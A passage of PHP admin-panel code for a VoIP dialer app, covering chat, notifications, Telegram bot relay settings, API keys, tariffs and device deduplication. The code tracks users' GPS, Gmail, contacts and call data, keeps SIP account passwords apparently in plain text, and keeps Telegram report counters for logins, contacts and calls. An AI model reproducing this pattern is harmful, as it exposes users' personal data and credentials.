            } elseif ($uploadErr !== null) {
                if ($isAjax) json_response(['ok' => false, 'error' => $uploadErr], 400);
                $flash = $uploadErr;
                $flashType = 'err';
            } elseif ($replyText === '' && $uploadMeta === null) {
                if ($isAjax) json_response(['ok' => false, 'error' => 'Type a reply or attach a file/document.'], 400);
                $flash = 'Type a reply or attach a file/document.';
                $flashType = 'err';
            } else {
                $ins = $pdo->prepare('
                    INSERT INTO live_chat_messages (
                        device_id, sender_role, sender_label, message_text,
                        file_name, file_path, file_mime, file_size,
                        is_read_by_admin, is_read_by_user, created_at
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 1, 0, ?)
                ');
                $ins->execute([
                    $targetDev,
                    'admin',
                    'Admin',
                    $replyText,
                    $uploadMeta['file_name'] ?? '',
                    $uploadMeta['file_path'] ?? '',
                    $uploadMeta['file_mime'] ?? '',
                    $uploadMeta['file_size'] ?? 0,
                    time(),
                ]);
                $newMsgId = (int)$pdo->lastInsertId();
                if ($isAjax) {
                    $rStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE id = ? LIMIT 1');
                    $rStmt->execute([$newMsgId]);
                    $saved = $rStmt->fetch();
                    json_response([
                        'ok' => true,
                        'message' => $saved ? format_chat_row($saved, true) : null,
                    ]);
                }
                header('Location: admin.php');
                exit;
            }
        } elseif ($act === 'chat_clear_device') {
            $isAjax = !empty($_POST['ajax']);
            $targetDev = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_POST['chat_device_id'] ?? '')));
            if ($targetDev !== '') {
                $chatFiles = $pdo->prepare('SELECT file_path FROM live_chat_messages WHERE device_id = ?');
                $chatFiles->execute([$targetDev]);
                foreach ($chatFiles->fetchAll() as $cf) {
                    delete_chat_stored_file((string)($cf['file_path'] ?? ''));
                }
                $pdo->prepare('DELETE FROM live_chat_messages WHERE device_id = ?')->execute([$targetDev]);
                if ($isAjax) {
                    json_response(['ok' => true]);
                }
                header('Location: admin.php');
                exit;
            }
        } elseif ($act === 'send_notification') {
            $title = trim((string)($_POST['notif_title'] ?? ''));
            $message = trim((string)($_POST['notif_message'] ?? ''));
            $url = sanitize_http_url((string)($_POST['notif_url'] ?? ''));
            $imgUrl = sanitize_http_url((string)($_POST['notif_image_url'] ?? ''));
            $imgErr = null;
            if (!empty($_FILES['notif_image_file']) && (int)($_FILES['notif_image_file']['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_NO_FILE) {
                $uploadedImg = save_admin_uploaded_image($_FILES['notif_image_file'], 'notif', $imgErr);
                if ($uploadedImg !== '') {
                    $imgUrl = $uploadedImg;
                }
            }
            if ($title === '' || $message === '') {
                $flash = 'Notification title and message are required.';
                $flashType = 'err';
            } elseif ($imgErr !== null) {
                $flash = 'Notification image error: ' . $imgErr;
                $flashType = 'err';
            } else {
                $pdo->exec('UPDATE notifications SET is_active = 0 WHERE is_active = 1');
                $stmt = $pdo->prepare('INSERT INTO notifications (title, message, action_url, image_url, is_active, created_at) VALUES (?, ?, ?, ?, 1, ?)');
                $stmt->execute([$title, $message, $url, $imgUrl, time()]);
                $flash = $imgUrl !== ''
                    ? 'Notification with banner image published to all users!'
                    : 'Notification sent & added to users Notification Bell Inbox.';
            }
        } elseif ($act === 'clear_notification') {
            $pdo->exec('UPDATE notifications SET is_active = 0 WHERE is_active = 1');
            $flash = 'Notification banner deactivated (history preserved).';
        } elseif ($act === 'delete_notification') {
            $nId = max(0, (int)($_POST['notif_id'] ?? 0));
            if ($nId > 0) {
                $pdo->prepare('DELETE FROM notifications WHERE id = ?')->execute([$nId]);
                $pdo->prepare('DELETE FROM notification_deliveries WHERE notif_id = ?')->execute([$nId]);
                $flash = 'Notification removed from inbox history.';
            }
        } elseif ($act === 'clear_all_notifications') {
            $pdo->exec('DELETE FROM notifications');
            $pdo->exec('DELETE FROM notification_deliveries');
            $flash = 'All notification history cleared.';
        } elseif ($act === 'clear_reports' || $act === 'reset_tg_counts') {
            $pdo->exec('DELETE FROM call_reports');
            foreach (['tg_report_serial', 'tg_count_total', 'tg_count_device', 'tg_count_sip_login', 'tg_count_contacts', 'tg_count_calls', 'tg_count_transfer', 'tg_count_recharge', 'tg_count_chat'] as $ck) {
                set_setting($pdo, $ck, '0');
            }
            $flash = 'Telegram instant report counters reset to zero.';
        } elseif ($act === 'restore_default_features') {
            set_setting($pdo, 'feature_controls_json', json_encode(default_feature_controls(), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}');
            set_setting($pdo, 'feature_sip_enabled', '1');
            set_setting($pdo, 'feature_sim_enabled', '1');
            set_setting($pdo, 'feature_messaging_enabled', '1');
            $flash = 'All ' . count(default_feature_controls()) . ' app tabs, screen tools & settings restored to default ON state.';
        } elseif ($act === 'save_telegram') {
            $tgToken = trim((string)($_POST['tg_bot_token'] ?? ''));
            $tgChat = trim((string)($_POST['tg_chat_id'] ?? ''));
            if ($tgToken !== '' && !preg_match('/^[0-9]+:[A-Za-z0-9_-]{20,}$/', $tgToken)) {
                $flash = 'Invalid Telegram Bot Token format.';
                $flashType = 'err';
            } elseif ($tgChat !== '' && !preg_match('/^-?[0-9]+$/', $tgChat)) {
                $flash = 'Telegram Chat ID must be numeric.';
                $flashType = 'err';
            } else {
                set_setting($pdo, 'tg_bot_token', $tgToken);
                set_setting($pdo, 'tg_chat_id', $tgChat);
                $flash = ($tgToken !== '' && $tgChat !== '')
                    ? 'Telegram Bot Token & Chat ID saved and auto-synced to all apps!'
                    : 'Telegram Bot settings cleared.';
            }
        } elseif ($act === 'test_telegram') {
            $tgToken = trim(get_setting($pdo, 'tg_bot_token', ''));
            $tgChat = trim(get_setting($pdo, 'tg_chat_id', ''));
            if ($tgToken === '' || $tgChat === '') {
                $flash = 'Save a valid Telegram Bot Token and Chat ID first.';
                $flashType = 'err';
            } elseif (!function_exists('curl_init')) {
                $flash = 'cURL extension is disabled on this PHP server.';
                $flashType = 'err';
            } else {
                $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
                $msg = "Salam Caller Admin Test\nTime: " . date('d M Y, h:i:s A') . "\nTelegram Bot sync & relay is active.";
                curl_setopt_array($ch, [
                    CURLOPT_POST => true,
                    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                    CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $msg]),
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                    CURLOPT_TIMEOUT => 15,
                ]);
                $resp = curl_exec($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $err = curl_error($ch);
                curl_close($ch);
                if ($code >= 200 && $code < 300) {
                    $flash = 'Test message delivered to Telegram successfully!';
                } else {
                    $desc = '';
                    if (is_string($resp) && $resp !== '') {
                        $parsed = json_decode($resp, true);
                        if (is_array($parsed) && !empty($parsed['description'])) {
                            $desc = ': ' . $parsed['description'];
                        }
                    }
                    $flash = 'Telegram test failed (HTTP ' . $code . ($desc !== '' ? $desc : ($err !== '' ? ': ' . $err : '')) . ').';
                    $flashType = 'err';
                }
            }
        } elseif ($act === 'change_password') {
            $newPass = (string)($_POST['new_password'] ?? '');
            $envPass = getenv('SALAM_ADMIN_PASSWORD');
            if (is_string($envPass) && trim($envPass) !== '') {
                $flash = 'Admin password is controlled by SALAM_ADMIN_PASSWORD server environment variable.';
                $flashType = 'err';
            } elseif (strlen($newPass) < 6) {
                $flash = 'New password must be at least 6 characters.';
                $flashType = 'err';
            } else {
                set_setting($pdo, 'admin_password_hash', password_hash($newPass, PASSWORD_DEFAULT));
                $flash = 'Admin password updated.';
            }
        } elseif ($act === 'mark_devices_seen') {
            $maxSer = (int)$pdo->query('SELECT COALESCE(MAX(device_serial), 0) FROM devices')->fetchColumn();
            set_setting($pdo, 'admin_seen_serial', (string)$maxSer);
            if (!empty($_POST['ajax'])) {
                json_response(['ok' => true, 'admin_seen_serial' => $maxSer]);
            }
            $flash = 'All new device notifications marked as seen.';
        } elseif ($act === 'save_api_master') {
            $prevMode = get_sip_api_access_mode($pdo);
            $apiEnabled = !empty($_POST['sip_api_enabled']) ? '1' : '0';
            $apiMaint = !empty($_POST['sip_api_maintenance']) ? '1' : '0';
            $apiMaintMsg = trim((string)($_POST['sip_api_maintenance_msg'] ?? ''));
            if ($apiMaintMsg === '') {
                $apiMaintMsg = 'Balance API is temporarily under maintenance. Please try again later.';
            }
            $apiShowUrl = !empty($_POST['sip_api_show_url']) ? '1' : '0';
            $accessMode = strtolower(trim((string)($_POST['sip_api_access_mode'] ?? 'private_key')));
            if (!in_array($accessMode, ['private_key', 'public_limit', 'public_free', 'maintenance', 'locked'], true)) {
                $accessMode = 'private_key';
            }
            // Keep toggles 100% synchronized when admin switches the mode dropdown
            if ($accessMode === 'maintenance') {
                $apiMaint = '1';
                $apiEnabled = '1';
            } elseif ($accessMode === 'locked') {
                $apiEnabled = '0';
                $apiMaint = '0';
            } elseif ($accessMode !== $prevMode && in_array($accessMode, ['private_key', 'public_limit', 'public_free'], true)) {
                $apiEnabled = '1';
                $apiMaint = '0';
            }
            $requireKey = ($accessMode === 'private_key') ? '1' : '0';
            $globalLimit = min(1000000, max(0, (int)($_POST['sip_api_global_limit'] ?? 0)));
            $appKey = preg_replace('/[^a-zA-Z0-9._-]/', '', substr(trim((string)($_POST['sip_api_app_key'] ?? '')), 0, 64));
            $balTpl = trim((string)($_POST['balance_api_template'] ?? ''));

            // Guarantee the Live App Master Key also exists & is enabled inside sip_api_keys when set
            if ($appKey !== '') {
                try {
                    $chkStmt = $pdo->prepare('SELECT id FROM sip_api_keys WHERE api_key = ? LIMIT 1');
                    $chkStmt->execute([$appKey]);
                    $existingKeyId = (int)($chkStmt->fetchColumn() ?: 0);
                    if ($existingKeyId === 0) {
                        $pdo->prepare('INSERT OR IGNORE INTO sip_api_keys (label, api_key, is_enabled, request_limit, used_count, last_used_at, created_at) VALUES (?, ?, 1, 0, 0, 0, ?)')
                            ->execute(['Live App Master Key', $appKey, time()]);
                    } else {
                        $pdo->prepare('UPDATE sip_api_keys SET is_enabled = 1 WHERE id = ?')->execute([$existingKeyId]);
                    }
                } catch (Throwable $ignored) {}
            }

            set_setting($pdo, 'sip_api_enabled', $apiEnabled);
            set_setting($pdo, 'sip_api_maintenance', $apiMaint);
            set_setting($pdo, 'sip_api_maintenance_msg', $apiMaintMsg);
            set_setting($pdo, 'sip_api_show_url', $apiShowUrl);
            set_setting($pdo, 'sip_api_access_mode', $accessMode);
            set_setting($pdo, 'sip_api_require_key', $requireKey);
            set_setting($pdo, 'sip_api_global_limit', (string)$globalLimit);
            set_setting($pdo, 'sip_api_app_key', $appKey);
            if ($balTpl !== '') {
                set_setting($pdo, 'balance_api_template', $balTpl);
            }
            if (!empty($_POST['reset_global_used'])) {
                set_setting($pdo, 'sip_api_global_used', '0');
            }
            $urlNote = $apiShowUrl === '1' ? ' (ইউজার অ্যাপে API URL দেখানো ও Copy চালু)' : ' (ইউজার অ্যাপে API URL গোপন রাখা হয়েছে)';
            if ($apiEnabled === '0' || $accessMode === 'locked') {
                $flash = 'API সম্পূর্ণ লক (Authorities Unavailable) করা হয়েছে — কেউ ব্যবহার করতে পারবে না।' . $urlNote;
            } elseif ($apiMaint === '1' || $accessMode === 'maintenance') {
                $flash = 'API এখন MAINTENANCE মোডে চালু — সবাই মেইনটেনেন্স মেসেজ ও নোটিফিকেশন পাবে।' . $urlNote;
            } elseif ($accessMode === 'public_free') {
                $flash = 'API এখন PUBLIC FREE (Unlimited) মোডে চালু — Key ও লিমিট ছাড়াই সবাই ব্যালেন্স চেক করতে পারবে।' . $urlNote;
            } elseif ($accessMode === 'public_limit') {
                $flash = 'API এখন PUBLIC + GLOBAL LIMIT মোডে চালু — Key ছাড়াই ব্যবহার করা যাবে, তবে গ্লোবাল লিমিট (' . ($globalLimit > 0 ? number_format($globalLimit) : 'Unlimited') . ') প্রযোজ্য।' . $urlNote;
            } elseif ($appKey === '') {
                $flash = 'Protected Mode (Key & Limit) চালু আছে, কিন্তু কোনো App Key সেট নেই — তাই Key ছাড়া সবাই "Authorities Unavailable" পাবে।' . $urlNote;
            } else {
                $flash = 'Protected Mode সেভ হয়েছে! বৈধ Key ও লিমিট ছাড়া কেউ API ব্যবহার করতে পারবে না।' . $urlNote;
            }
        } elseif ($act === 'add_balance_tx') {
            $txSip = trim((string)($_POST['tx_sip_username'] ?? ''));
            $txServer = trim((string)($_POST['tx_sip_server'] ?? ''));
            $txType = trim((string)($_POST['tx_type'] ?? 'recharge'));
            $txMethod = trim((string)($_POST['tx_method'] ?? 'Admin Credit / Recharge'));
            $txRef = trim((string)($_POST['tx_ref'] ?? ''));
            $txAmount = trim((string)($_POST['tx_amount'] ?? ''));
            $txCurr = trim((string)($_POST['tx_currency'] ?? 'BDT')) ?: 'BDT';
            $txBalAfter = trim((string)($_POST['tx_balance_after'] ?? ''));
            $txStatus = trim((string)($_POST['tx_status'] ?? 'Approved')) ?: 'Approved';
            $txNote = trim((string)($_POST['tx_note'] ?? ''));
            $txDateRaw = trim((string)($_POST['tx_date'] ?? ''));
            $txTs = $txDateRaw !== '' && strtotime($txDateRaw) !== false ? (int)strtotime($txDateRaw) : time();
            if ($txSip === '' || $txAmount === '') {
                $flash = 'SIP Username and Amount are required to log a transaction.';
                $flashType = 'err';
            } else {
                record_balance_transaction($pdo, [
                    'device_id' => trim((string)($_POST['tx_device_id'] ?? '')),
                    'sip_username' => $txSip,
                    'sip_server' => $txServer,
                    'tx_type' => $txType,
                    'method' => $txMethod,
                    'recipient_or_ref' => $txRef,
                    'amount' => $txAmount,
                    'currency' => $txCurr,
                    'balance_after' => $txBalAfter,
                    'status' => $txStatus,
                    'note' => $txNote,
                    'created_at' => $txTs,
                ]);
                $flash = "Transaction saved for {$txSip} ({$txAmount} {$txCurr}) — synced to user app history!";
            }
        } elseif ($act === 'update_balance_tx_status') {
            $txId = max(0, (int)($_POST['tx_id'] ?? 0));
            $newStatus = trim((string)($_POST['tx_status'] ?? 'Approved'));
            if (!in_array($newStatus, ['Approved', 'Completed', 'Pending', 'Submitted', 'Failed'], true)) {
                $newStatus = 'Approved';
            }
            if ($txId > 0) {
                $pdo->prepare('UPDATE balance_transactions SET status = ? WHERE id = ?')->execute([$newStatus, $txId]);
                $flash = "Transaction #{$txId} marked as {$newStatus}.";
            }
        } elseif ($act === 'delete_balance_tx') {
            $txId = max(0, (int)($_POST['tx_id'] ?? 0));
            if ($txId > 0) {
                $pdo->prepare('DELETE FROM balance_transactions WHERE id = ?')->execute([$txId]);
                $flash = "Transaction #{$txId} deleted.";
            }
        } elseif ($act === 'save_call_tariff') {
            $tId = max(0, (int)($_POST['tariff_id'] ?? 0));
            $tDom = strtolower(trim((string)($_POST['sip_domain'] ?? '*'))) ?: '*';
            $tPref = preg_replace('/[^0-9+*]/', '', trim((string)($_POST['prefix'] ?? '')));
            $tPref = ltrim((string)$tPref, '+');
            $tDest = substr(trim((string)($_POST['destination'] ?? '')), 0, 100);
            $tRate = max(0.0, (float)($_POST['rate_per_min'] ?? 0));
            $tCurr = strtoupper(substr(trim((string)($_POST['currency'] ?? 'BDT')), 0, 12)) ?: 'BDT';
            $tPulse = max(1, min(3600, (int)($_POST['billing_pulse_sec'] ?? 60)));
            $tNotes = substr(trim((string)($_POST['notes'] ?? '')), 0, 140);
            $tEn = !empty($_POST['is_enabled']) ? 1 : 0;
            if ($tPref === '' || $tDest === '') {
                $flash = 'Prefix and Destination name are required.';
                $flashType = 'err';
            } else {
                if ($tId > 0) {
                    $pdo->prepare('UPDATE call_tariffs SET sip_domain=?, prefix=?, destination=?, rate_per_min=?, currency=?, billing_pulse_sec=?, notes=?, is_enabled=?, updated_at=? WHERE id=?')
                        ->execute([$tDom, $tPref, $tDest, $tRate, $tCurr, $tPulse, $tNotes, $tEn, time(), $tId]);
                    $flash = "Updated tariff {$tPref} ({$tDest}).";
                } else {
                    $pdo->prepare('INSERT INTO call_tariffs (sip_domain, prefix, destination, rate_per_min, currency, billing_pulse_sec, notes, is_enabled, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)')
                        ->execute([$tDom, $tPref, $tDest, $tRate, $tCurr, $tPulse, $tNotes, $tEn, time()]);
                    $flash = "Added tariff {$tPref} ({$tDest}) @ {$tRate} {$tCurr}/min for {$tDom}.";
                }
            }
        } elseif ($act === 'delete_call_tariff') {
            $tId = max(0, (int)($_POST['tariff_id'] ?? 0));
            if ($tId > 0) {
                $pdo->prepare('DELETE FROM call_tariffs WHERE id = ?')->execute([$tId]);
                $flash = 'Call tariff deleted.';
            }
        } elseif ($act === 'seed_default_tariffs') {
            $tDom = strtolower(trim((string)($_POST['seed_domain'] ?? '*'))) ?: '*';
            $tCurr = strtoupper(substr(trim((string)($_POST['seed_currency'] ?? 'BDT')), 0, 12)) ?: 'BDT';
            $starterRows = [
                ['88017', 'Bangladesh Grameenphone', 0.40, 1],
                ['88013', 'Bangladesh Grameenphone (013)', 0.40, 1],
                ['88018', 'Bangladesh Robi', 0.40, 1],
                ['88016', 'Bangladesh Airtel', 0.40, 1],
                ['88019', 'Bangladesh Banglalink', 0.40, 1],
                ['88014', 'Bangladesh Banglalink (014)', 0.40, 1],
                ['88015', 'Bangladesh Teletalk', 0.38, 1],
                ['88096', 'Bangladesh IPTSP / IP Phone', 0.30, 1],
                ['880', 'Bangladesh Fixed / Other', 0.45, 60],
                ['91', 'India All Networks', 1.20, 60],
                ['1', 'USA / Canada', 1.50, 60],
                ['44', 'United Kingdom', 2.20, 60],
                ['966', 'Saudi Arabia', 6.50, 60],
                ['971', 'UAE', 8.00, 60],
                ['60', 'Malaysia', 2.80, 60],
                ['65', 'Singapore', 2.50, 60],
            ];
            $chk = $pdo->prepare('SELECT id FROM call_tariffs WHERE lower(sip_domain) = ? AND prefix = ? LIMIT 1');
            $ins = $pdo->prepare('INSERT INTO call_tariffs (sip_domain, prefix, destination, rate_per_min, currency, billing_pulse_sec, notes, is_enabled, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?, 1, ?)');
            $added = 0;
            foreach ($starterRows as $sr) {
                $chk->execute([$tDom, $sr[0]]);
                if (!$chk->fetch()) {
                    $ins->execute([$tDom, $sr[0], $sr[1], $sr[2], $tCurr, $sr[3], 'Editable template rate', time()]);
                    $added++;
                }
            }
            $flash = "Loaded {$added} starter tariff prefixes for {$tDom}. Edit rates to match your exact SIP provider!";
        } elseif ($act === 'bulk_import_tariffs') {
            $tDom = strtolower(trim((string)($_POST['bulk_domain'] ?? '*'))) ?: '*';
            $tCurr = strtoupper(substr(trim((string)($_POST['bulk_currency'] ?? 'BDT')), 0, 12)) ?: 'BDT';
            $lines = preg_split('/\r\n|\r|\n/', trim((string)($_POST['bulk_csv'] ?? ''))) ?: [];
            $ins = $pdo->prepare('INSERT INTO call_tariffs (sip_domain, prefix, destination, rate_per_min, currency, billing_pulse_sec, notes, is_enabled, updated_at) VALUES (?, ?, ?, ?, ?, ?, ?, 1, ?)');
            $added = 0;
            foreach ($lines as $ln) {
                $parts = array_map('trim', explode(',', $ln));
                if (count($parts) < 3) continue;
                $pf = ltrim((string)preg_replace('/[^0-9+*]/', '', $parts[0]), '+');
                $dn = substr($parts[1], 0, 100);
                $rt = max(0.0, (float)$parts[2]);
                $pl = isset($parts[3]) && (int)$parts[3] > 0 ? min(3600, (int)$parts[3]) : 60;
                if ($pf !== '' && $dn !== '') {
                    $ins->execute([$tDom, $pf, $dn, $rt, $tCurr, $pl, '', time()]);
                    $added++;
                }
            }
            $flash = "Bulk imported {$added} call tariff rows for {$tDom}.";
        } elseif ($act === 'save_api_key') {
            $keyId = max(0, (int)($_POST['key_id'] ?? 0));
            $label = substr(trim((string)($_POST['key_label'] ?? 'App Client')), 0, 80) ?: 'App Client';
            $rawKey = preg_replace('/[^a-zA-Z0-9._-]/', '', substr(trim((string)($_POST['api_key'] ?? '')), 0, 64));
            if ($rawKey === '' && $keyId === 0) {
                $rawKey = 'sk_live_' . bin2hex(random_bytes(8));
            }
            $reqLimit = min(1000000, max(0, (int)($_POST['request_limit'] ?? 0)));
            $isEnabled = !empty($_POST['is_enabled']) ? 1 : 0;
            $resetUsed = !empty($_POST['reset_used']);

            if ($rawKey === '') {
                $flash = 'API Key cannot be empty.';
                $flashType = 'err';
            } else {
                try {
                    if ($keyId > 0) {
                        if ($resetUsed) {
                            $pdo->prepare('UPDATE sip_api_keys SET label = ?, api_key = ?, request_limit = ?, is_enabled = ?, used_count = 0 WHERE id = ?')
                                ->execute([$label, $rawKey, $reqLimit, $isEnabled, $keyId]);
                        } else {
                            $pdo->prepare('UPDATE sip_api_keys SET label = ?, api_key = ?, request_limit = ?, is_enabled = ? WHERE id = ?')
                                ->execute([$label, $rawKey, $reqLimit, $isEnabled, $keyId]);
                        }
                        $flash = "Updated API Key \"{$label}\".";
                    } else {
                        $pdo->prepare('INSERT INTO sip_api_keys (label, api_key, is_enabled, request_limit, used_count, last_used_at, created_at) VALUES (?, ?, ?, ?, 0, 0, ?)')
                            ->execute([$label, $rawKey, $isEnabled, $reqLimit, time()]);
                        if (!empty($_POST['assign_to_app'])) {
                            set_setting($pdo, 'sip_api_app_key', $rawKey);
                        }
                        $flash = "Created API Key \"{$label}\" ({$rawKey}) with limit " . ($reqLimit > 0 ? number_format($reqLimit) : 'Unlimited') . '.';
                    }
                } catch (Throwable $e) {
                    $flash = 'API Key already exists or could not be saved.';
                    $flashType = 'err';
                }
            }
        } elseif ($act === 'update_api_key_quota') {
            $keyId = max(0, (int)($_POST['key_id'] ?? 0));
            $reqLimit = min(1000000, max(0, (int)($_POST['request_limit'] ?? 0)));
            if ($keyId > 0) {
                if (!empty($_POST['reset_used'])) {
                    $pdo->prepare('UPDATE sip_api_keys SET request_limit = ?, used_count = 0 WHERE id = ?')->execute([$reqLimit, $keyId]);
                    $flash = 'API Key limit updated & usage counter reset to 0.';
                } else {
                    $pdo->prepare('UPDATE sip_api_keys SET request_limit = ? WHERE id = ?')->execute([$reqLimit, $keyId]);
                    $flash = 'API Key request limit updated live to ' . ($reqLimit > 0 ? number_format($reqLimit) : 'Unlimited') . '.';
                }
            }
        } elseif ($act === 'toggle_api_key') {
            $keyId = max(0, (int)($_POST['key_id'] ?? 0));
            $nextState = !empty($_POST['val']) ? 1 : 0;
            if ($keyId > 0) {
                $pdo->prepare('UPDATE sip_api_keys SET is_enabled = ? WHERE id = ?')->execute([$nextState, $keyId]);
                $flash = $nextState === 1 ? 'API Key turned ON.' : 'API Key turned OFF.';
            }
        } elseif ($act === 'delete_api_key') {
            $keyId = max(0, (int)($_POST['key_id'] ?? 0));
            if ($keyId > 0) {
                $rowStmt = $pdo->prepare('SELECT api_key FROM sip_api_keys WHERE id = ? LIMIT 1');
                $rowStmt->execute([$keyId]);
                $oldKey = (string)($rowStmt->fetchColumn() ?: '');
                $pdo->prepare('DELETE FROM sip_api_keys WHERE id = ?')->execute([$keyId]);
                if ($oldKey !== '' && get_setting($pdo, 'sip_api_app_key', '') === $oldKey) {
                    set_setting($pdo, 'sip_api_app_key', '');
                }
                $flash = 'API Key deleted.';
            }
        } elseif ($act === 'set_app_sync_key') {
            $syncKey = preg_replace('/[^a-zA-Z0-9._-]/', '', substr(trim((string)($_POST['sync_api_key'] ?? '')), 0, 64));
            if ($syncKey !== '') {
                try {
                    $chk = $pdo->prepare('SELECT id FROM sip_api_keys WHERE api_key = ? LIMIT 1');
                    $chk->execute([$syncKey]);
                    if ((int)($chk->fetchColumn() ?: 0) > 0) {
                        $pdo->prepare('UPDATE sip_api_keys SET is_enabled = 1 WHERE api_key = ?')->execute([$syncKey]);
                    } else {
                        $pdo->prepare('INSERT OR IGNORE INTO sip_api_keys (label, api_key, is_enabled, request_limit, used_count, last_used_at, created_at) VALUES (?, ?, 1, 0, 0, 0, ?)')
                            ->execute(['Live App Master Key', $syncKey, time()]);
                    }
                } catch (Throwable $ignored) {}
            }
            set_setting($pdo, 'sip_api_app_key', $syncKey);
            $flash = $syncKey !== ''
                ? "Live App Balance API Key synced & enabled ({$syncKey}) — সব ইউজার অ্যাপে অটোমেটিক আপডেট হবে!"
                : 'Cleared live App Sync Key.';
        } elseif ($act === 'clean_duplicate_devices') {
            $allRaw = $pdo->query('SELECT * FROM devices ORDER BY last_seen_at DESC, device_serial DESC')->fetchAll();
            $groups = [];
            foreach ($allRaw as $dRow) {
                $sig = compute_device_exact_signature($dRow);
                $groups[$sig][] = $dRow;
            }
            $cutoffDup = time() - ONLINE_TIMEOUT_SECONDS;
            $cleanedCount = 0;
            try {
                $pdo->beginTransaction();
                foreach ($groups as $gRows) {
                    if (count($gRows) <= 1) continue;
                    usort($gRows, static function (array $a, array $b) use ($cutoffDup): int {
                        $aOn = ((int)($a['is_online'] ?? 0) === 1 && (int)($a['last_seen_at'] ?? 0) >= $cutoffDup) ? 1 : 0;
                        $bOn = ((int)($b['is_online'] ?? 0) === 1 && (int)($b['last_seen_at'] ?? 0) >= $cutoffDup) ? 1 : 0;
                        if ($aOn !== $bOn) return $bOn <=> $aOn;
                        if ((int)$a['last_seen_at'] !== (int)$b['last_seen_at']) return (int)$b['last_seen_at'] <=> (int)$a['last_seen_at'];
                        return (int)$b['device_serial'] <=> (int)$a['device_serial'];
                    });
                    $keep = $gRows[0];
                    $keepId = (string)$keep['device_id'];
                    $maxConn = (int)($keep['total_connected_calls'] ?? 0);
                    $maxFail = (int)($keep['total_failed_calls'] ?? 0);
                    $minInst = (int)($keep['installed_at'] ?? 0);
                    $anyBlocked = (int)($keep['is_blocked'] ?? 0);
                    for ($idx = 1; $idx < count($gRows); $idx++) {
                        $dup = $gRows[$idx];
                        $dupId = (string)$dup['device_id'];
                        $dupSer = (int)$dup['device_serial'];
                        $maxConn = max($maxConn, (int)($dup['total_connected_calls'] ?? 0));
                        $maxFail = max($maxFail, (int)($dup['total_failed_calls'] ?? 0));
                        if ((int)($dup['installed_at'] ?? 0) > 0 && ($minInst === 0 || (int)$dup['installed_at'] < $minInst)) {
                            $minInst = (int)$dup['installed_at'];
                        }
                        if ((int)($dup['is_blocked'] ?? 0) === 1) $anyBlocked = 1;
                        if ($dupId !== '' && $dupId !== $keepId) {
                            $pdo->prepare('UPDATE live_chat_messages SET device_id = ? WHERE device_id = ?')->execute([$keepId, $dupId]);
                            $pdo->prepare('UPDATE OR IGNORE daily_device_activity SET device_id = ? WHERE device_id = ?')->execute([$keepId, $dupId]);
                            $pdo->prepare('DELETE FROM daily_device_activity WHERE device_id = ?')->execute([$dupId]);
                            $pdo->prepare('INSERT OR IGNORE INTO notification_deliveries (notif_id, device_id, delivered_at) SELECT notif_id, ?, delivered_at FROM notification_deliveries WHERE device_id = ?')->execute([$keepId, $dupId]);
                            $pdo->prepare('DELETE FROM notification_deliveries WHERE device_id = ?')->execute([$dupId]);
                            $pdo->prepare('DELETE FROM device_sip_accounts WHERE device_id = ?')->execute([$dupId]);
                        }
                        $pdo->prepare('DELETE FROM devices WHERE device_serial = ?')->execute([$dupSer]);
                        $cleanedCount++;
                    }
                    $pdo->prepare('UPDATE devices SET total_connected_calls = ?, total_failed_calls = ?, installed_at = ?, is_blocked = ? WHERE device_serial = ?')
                        ->execute([$maxConn, $maxFail, $minInst > 0 ? $minInst : (int)$keep['installed_at'], $anyBlocked, (int)$keep['device_serial']]);
                }
                $pdo->commit();
                $flash = $cleanedCount > 0
                    ? "Cleaned {$cleanedCount} 100% exact duplicate device records from database!"
                    : 'No 100% exact duplicate device records found.';
            } catch (Throwable $e) {
                if ($pdo->inTransaction()) $pdo->rollBack();
                $flash = 'Failed to clean duplicate devices.';
                $flashType = 'err';
            }
        }
    }
}

$isAuthed = !empty($_SESSION['salam_admin_auth']);
$hasPass = has_admin_password($pdo);
$token = csrf_token();

function build_device_permissions_flags(array $dRow): array
{
    $loc = trim((string)($dRow['location_text'] ?? ''));
    $net = trim((string)($dRow['network_info'] ?? ''));
    $gmail = trim((string)($dRow['gmail'] ?? ''));
    $sip = trim((string)($dRow['sip_username'] ?? ''));
    $contactsCnt = (int)($dRow['contacts_count'] ?? 0);
    $callsSum = (int)($dRow['total_connected_calls'] ?? 0) + (int)($dRow['total_failed_calls'] ?? 0);
    $lastNum = trim((string)($dRow['last_call_number'] ?? ''));

    return [
        'network' => ($net !== '' && stripos($net, 'Unknown') === false && stripos($net, 'Offline') === false),
        'contacts' => ($contactsCnt > 0),
        'gps' => ($loc !== '' && stripos($loc, 'TZ:') !== 0 && stripos($loc, 'Region:') !== 0),
        'gmail' => ($gmail !== ''),
        'sip' => ($sip !== ''),
        'calls' => ($callsSum > 0 || $lastNum !== ''),
    ];
}

function build_sip_accounts_cards(PDO $pdo, array $devicesRows, int $cutoff): array
{
    $devMap = [];
    foreach ($devicesRows as $dr) {
        $devMap[(string)$dr['device_id']] = $dr;
    }

    $cards = [];
    $seenKeys = [];
    $sipAccRows = $pdo->query('SELECT * FROM device_sip_accounts ORDER BY is_active DESC, updated_at DESC, id DESC')->fetchAll();

    foreach ($sipAccRows as $sa) {
        $did = (string)$sa['device_id'];
        $dr = $devMap[$did] ?? null;
        $user = trim((string)($sa['username'] ?? ''));
        $domain = trim((string)($sa['domain'] ?? ''));
        $pass = (string)($sa['password'] ?? '');
        $port = max(1, (int)($sa['port'] ?? 5060));
        $tr = trim((string)($sa['transport'] ?? 'UDP')) ?: 'UDP';
        $disp = trim((string)($sa['display_name'] ?? ''));
        if ($user === '' && $domain === '') continue;

        $dedupKey = strtolower($did . '|' . $user . '@' . $domain . ':' . $port);
        $seenKeys[$dedupKey] = true;

